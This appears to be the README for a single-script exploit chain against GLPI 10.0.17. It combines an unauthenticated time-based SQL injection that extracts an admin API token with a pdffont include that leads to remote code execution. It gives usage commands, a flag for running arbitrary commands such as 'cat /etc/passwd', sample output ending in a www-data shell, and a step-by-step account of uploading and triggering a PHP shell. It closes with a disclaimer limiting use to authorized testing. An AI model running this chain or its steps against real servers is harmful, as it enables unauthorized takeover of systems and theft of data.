# GLPI 10.0.17 — Chained RCE

Single-script exploit chain for GLPI 10.0.17, combining:

- **CVE-2025-24799** — unauthenticated SQL injection in the inventory endpoint (`/index.php/ajax/`)
- **CVE-2025-24801** — authenticated RCE via the `pdffont` TCPDF include

One command takes an unauthenticated position to a `www-data` shell.

## Requirements

```bash
pip install requests beautifulsoup4
```

Python 3.7+.

## Usage

```bash
# Full chain — SQLi → api_token → login → RCE
python3 exploit.py --url http://TARGET

# Skip the ~90 s SQLi stage with a known token
python3 exploit.py --url http://TARGET --token <api_token>

# Skip SQLi + login with an existing session cookie
python3 exploit.py --url http://TARGET --cookie "glpi_xxx=yyy"

# Run any command on the target
python3 exploit.py --url http://TARGET --token <tok> --cmd "cat /etc/passwd"
```

## Flags

| Flag | Description |
|---|---|
| `--url` | Target base URL (required) |
| `--cmd` | Command to execute on the target (default: `id`) |
| `--token` | Skip SQLi extraction, use this `api_token` |
| `--cookie` | Skip SQLi + login, reuse this session cookie (`name=value`) |

## Example

```bash
python3 exploit.py --url http://127.0.0.1
```

```text
[*] Stage 1 — CVE-2025-24799 (unauthenticated SQLi)
  [+] injection works
  [+] glpi_users exists
  [*] extracting api_token (binary search, ~90s)...
  [>] token: c439b8ec532a176be14283cacee4567b02a9bbc4
  [+] api_token = c439b8ec532a176be14283cacee4567b02a9bbc4
[*] Stage 2 — authenticate via /front/login.php (user_token)
  [+] admin session: glpi_c1df5875870745c356a13bc83d0ddff9
[*] Stage 3 — CVE-2025-24801 (pdffont LFI → RCE)
  [!] update didn't persist (ext=?), creating new type
  [+] created new Document Type with php
  [+] uploaded pwn9979c95a.php
  [+] pdffont = /var/www/html/files/_tmp/pwn9979c95a

[✓] id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

## How it works

1. **Stage 1 — SQLi.** Time-based blind injection against `/index.php/ajax/`, binary search over ASCII to extract `glpi_users.api_token`. Double-delay confirmation filters network jitter.
2. **Stage 2 — Login.** POSTs the token as `user_token` to `/front/login.php` alongside CSRF and the dynamic `field*` inputs. Returns an admin session.
3. **Stage 3 — RCE.** Enables `php` in a Document Type, uploads a shell via `/ajax/fileupload.php`, sets `pdffont` to the uploaded path, and triggers TCPDF's `include()` via `report.dynamic.php`.

## Notes

- `_tmp` is cleaned by GLPI between requests. Upload, `pdffont` update, and trigger run back-to-back with no idle HTTP calls.
- If updating Document Type 1 doesn't persist, the script falls back to creating a new type dedicated to `php`.
- Success is detected via `Content-Type: text/plain` from the shell, not by matching `uid=` — so commands like `cat /etc/passwd` work.

## Disclaimer

For authorized testing and CTF environments only. Do not use against systems you don't have permission to test.
